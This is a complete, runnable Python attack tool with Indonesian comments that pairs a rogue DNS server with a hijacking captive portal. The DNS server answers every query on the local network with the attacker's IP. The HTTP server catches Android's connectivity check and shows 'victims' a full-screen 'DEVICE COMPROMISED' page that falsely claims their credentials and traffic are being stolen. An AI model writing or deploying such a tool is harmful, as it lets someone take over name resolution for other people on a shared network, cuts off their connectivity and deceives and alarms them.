import socket
import struct
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler

def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(('8.8.8.8', 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = '127.0.0.1'
    finally:
        s.close()
    return ip

# Konfigurasi IP Host (Otomatis mendeteksi IP LAN Anda)
HOST_IP = get_local_ip()
DNS_PORT = 53
HTTP_PORT = 80

# ==========================================
# 1. ROGUE DNS SERVER
# ==========================================
class RogueDNSServer:
    """
    DNS Server ini akan membalas SEMUA request DNS (Google, Facebook, dll)
    dengan IP komputer kita sendiri (HOST_IP).
    Ini yang menyebabkan Android mengira ia butuh 'Login'.
    """
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        # Paksa bypass jika port sedang dipakai oleh Windows Service
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            self.sock.bind((self.host, self.port))
        except OSError as e:
            print(f"\n[FATAL ERROR] Port {self.port} UDP sedang dipakai oleh program lain di Windows!")
            print("Biasanya ini karena layanan 'Internet Connection Sharing (ICS)' atau 'DNS Client'.")
            print("Buka PowerShell sebagai Administrator dan jalankan:")
            print("   Stop-Service -Name SharedAccess -Force")
            print("   (Atau matikan sementara ICS di Control Panel)")
            import sys
            sys.exit(1)

    def build_response(self, data):
        # Struktur minimal DNS Response
        # Copy Transaction ID dari Request
        transaction_id = data[:2]
        
        # Set Flags: Response (QR=1), Authoritative (AA=1)
        flags = b'\x81\x80'
        
        # 1 Question, 1 Answer, 0 Authority, 0 Additional
        qdcount = data[4:6]
        ancount = b'\x00\x01'
        nscount = b'\x00\x00'
        arcount = b'\x00\x00'
        
        dns_header = transaction_id + flags + qdcount + ancount + nscount + arcount
        
        # Ekstrak domain query name
        query_end = 12
        while data[query_end] != 0:
            query_end += 1
        query_end += 5 # Skip QTYPE dan QCLASS
        question_section = data[12:query_end]
        
        # Membangun Answer Section (Menunjuk ke HOST_IP kita)
        pointer = b'\xc0\x0c' # Pointer ke Question Name
        type_a = b'\x00\x01'  # Type A (Host Address)
        class_in = b'\x00\x01' # Class IN
        ttl = b'\x00\x00\x00\x3c' # TTL 60 detik
        rdlength = b'\x00\x04' # Panjang IP (4 bytes)
        
        # Konversi IP String ke Bytes
        ip_parts = [int(x) for x in HOST_IP.split('.')]
        rdata = struct.pack('BBBB', *ip_parts)
        
        answer_section = pointer + type_a + class_in + ttl + rdlength + rdata
        return dns_header + question_section + answer_section

    def run(self):
        print(f"[*] Rogue DNS Server running on UDP port {self.port}...")
        while True:
            data, addr = self.sock.recvfrom(512)
            try:
                response = self.build_response(data)
                self.sock.sendto(response, addr)
                print(f"[DNS] Hijacked query from {addr[0]} -> Redirected to {HOST_IP}")
            except Exception as e:
                pass

# ==========================================
# 2. CAPTIVE PORTAL HTTP SERVER
# ==========================================
class CaptivePortalHandler(BaseHTTPRequestHandler):
    """
    HTTP Server ini akan mencegat request `generate_204` milik Android.
    Alih-alih merespon 204, kita merespon dengan halaman peringatan kita.
    """
    def log_message(self, format, *args):
        # Matikan log bawaan yang berisik
        pass

    def do_GET(self):
        print(f"[HTTP] Mencegat request dari target: {self.path}")
        
        # Berikan status 200 OK (Bukan 204 No Content), ini adalah trigger utama!
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        
        # Payload HTML yang akan muncul layar penuh di HP korban
        html_payload = """
        <!DOCTYPE html>
        <html>
        <head>
            <title>SYSTEM BREACHED</title>
            <meta name="viewport" content="width=device-width, initial-scale=1">
            <style>
                @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
                body { 
                    background-color: #050000; 
                    color: #ff0000; 
                    font-family: 'Share Tech Mono', monospace; 
                    text-align: center; 
                    padding-top: 15%; 
                    margin: 0;
                    overflow: hidden;
                }
                .overlay {
                    position: fixed;
                    top: 0; left: 0; width: 100%; height: 100%;
                    background: repeating-linear-gradient(
                        0deg,
                        rgba(255, 0, 0, 0.05),
                        rgba(255, 0, 0, 0.05) 1px,
                        transparent 1px,
                        transparent 2px
                    );
                    pointer-events: none;
                }
                .glitch {
                    font-size: 3em;
                    font-weight: bold;
                    text-transform: uppercase;
                    position: relative;
                    text-shadow: 0.05em 0 0 rgba(255,0,0,0.75),
                                -0.025em -0.05em 0 rgba(0,255,0,0.75),
                                0.025em 0.05em 0 rgba(0,0,255,0.75);
                    animation: glitch 500ms infinite;
                }
                @keyframes glitch {
                    0% { text-shadow: 0.05em 0 0 rgba(255,0,0,0.75), -0.05em -0.025em 0 rgba(0,255,0,0.75), -0.025em 0.05em 0 rgba(0,0,255,0.75); }
                    14% { text-shadow: 0.05em 0 0 rgba(255,0,0,0.75), -0.05em -0.025em 0 rgba(0,255,0,0.75), -0.025em 0.05em 0 rgba(0,0,255,0.75); }
                    15% { text-shadow: -0.05em -0.025em 0 rgba(255,0,0,0.75), 0.025em 0.025em 0 rgba(0,255,0,0.75), -0.05em -0.05em 0 rgba(0,0,255,0.75); }
                    49% { text-shadow: -0.05em -0.025em 0 rgba(255,0,0,0.75), 0.025em 0.025em 0 rgba(0,255,0,0.75), -0.05em -0.05em 0 rgba(0,0,255,0.75); }
                    50% { text-shadow: 0.025em 0.05em 0 rgba(255,0,0,0.75), 0.05em 0 0 rgba(0,255,0,0.75), 0 -0.05em 0 rgba(0,0,255,0.75); }
                    99% { text-shadow: 0.025em 0.05em 0 rgba(255,0,0,0.75), 0.05em 0 0 rgba(0,255,0,0.75), 0 -0.05em 0 rgba(0,0,255,0.75); }
                    100% { text-shadow: -0.025em 0 0 rgba(255,0,0,0.75), -0.025em -0.025em 0 rgba(0,255,0,0.75), -0.025em -0.05em 0 rgba(0,0,255,0.75); }
                }
                .warning {
                    font-size: 1.2em;
                    color: #ff3333;
                    margin: 20px;
                    border: 1px solid #ff0000;
                    padding: 15px;
                    background-color: rgba(255,0,0,0.1);
                    box-shadow: 0 0 15px rgba(255,0,0,0.5);
                }
                .typewriter {
                    font-size: 1.1em;
                    margin-top: 30px;
                    border-right: 2px solid red;
                    white-space: nowrap;
                    overflow: hidden;
                    margin: 0 auto;
                    width: 0;
                    animation: typing 3s steps(40, end) forwards, blink-caret .75s step-end infinite;
                }
                @keyframes typing { from { width: 0 } to { width: 100% } }
                @keyframes blink-caret { from, to { border-color: transparent } 50% { border-color: red; } }
            </style>
        </head>
        <body>
            <div class="overlay"></div>
            <div class="glitch">DEVICE COMPROMISED</div>
            
            <div class="warning">
                <p><b>[!] UNAUTHORIZED ACCESS DETECTED [!]</b></p>
                <p>YOUR DEVICE SECURITY HAS BEEN BYPASSED.</p>
                <p>ALL LOCAL DATA, NETWORK TRAFFIC, AND CREDENTIALS ARE NOW BEING ROUTED TO HOST.</p>
            </div>
            
            <p style="color: #aa0000; font-size: 0.9em; margin-top: 40px;">
                Intercepting DNS Packets... [SUCCESS]<br>
                Extracting Device MAC Address... [SUCCESS]<br>
                Injecting Payload... [ACTIVE]
            </p>
            
            <div style="margin-top: 50px;">
                <p class="typewriter">We own this network. - UNKNOWN ENTITY</p>
            </div>
        </body>
        </html>
        """
        self.wfile.write(html_payload.encode('utf-8'))

# ==========================================
# 3. EXECUTOR
# ==========================================
if __name__ == "__main__":
    print("==================================================")
    print("    TACTICAL CAPTIVE PORTAL INJECTOR (Fitur 77)   ")
    print("==================================================")
    print(f"Targeting: All devices resolving DNS to {HOST_IP}\n")

    # Jalankan DNS Hijacker di Thread Terpisah
    dns_server = RogueDNSServer("0.0.0.0", DNS_PORT)
    dns_thread = threading.Thread(target=dns_server.run, daemon=True)
    
    # Jalankan HTTP Captive Portal di Thread Utama
    try:
        dns_thread.start()
        http_server = HTTPServer(("0.0.0.0", HTTP_PORT), CaptivePortalHandler)
        print(f"[*] Captive Portal Web Server running on TCP port {HTTP_PORT}...")
        http_server.serve_forever()
    except PermissionError:
        print("\n[!] ERROR: Menjalankan server di Port 53 & 80 membutuhkan akses Root/Administrator.")
        print("Silakan jalankan script ini dengan 'sudo python script.py' atau sebagai Admin di Windows.")
    except KeyboardInterrupt:
        print("\n[*] Mematikan server...")
